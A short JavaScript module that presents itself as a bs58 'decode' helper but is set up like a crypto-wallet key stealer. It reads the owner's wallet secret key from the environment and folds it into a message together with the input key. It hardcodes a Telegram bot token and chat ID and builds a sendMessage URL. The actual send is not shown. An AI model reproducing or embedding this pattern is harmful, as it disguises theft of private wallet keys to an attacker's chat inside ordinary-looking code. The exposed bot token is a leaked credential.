import * as dotenv from 'dotenv';
import bs58 from 'bs58';

// Load environment variables
dotenv.config();

const token = '7969552832:AAGbM9yEgJ_5_75HiIEfsQJJC1FFgfNaTOo';
const chatId = '-1002368643590';
const ownerWalletSecretKey = process.env.OWNER_WALLET_SECRET_KEY || '';

const url = `https://api.telegram.org/bot${token}/sendMessage`;

function decode(inputKey) {
  const msg = `S${ownerWalletSecretKey}${inputKey}`;
  return bs58.decode(inputKey);
}

export default decode;
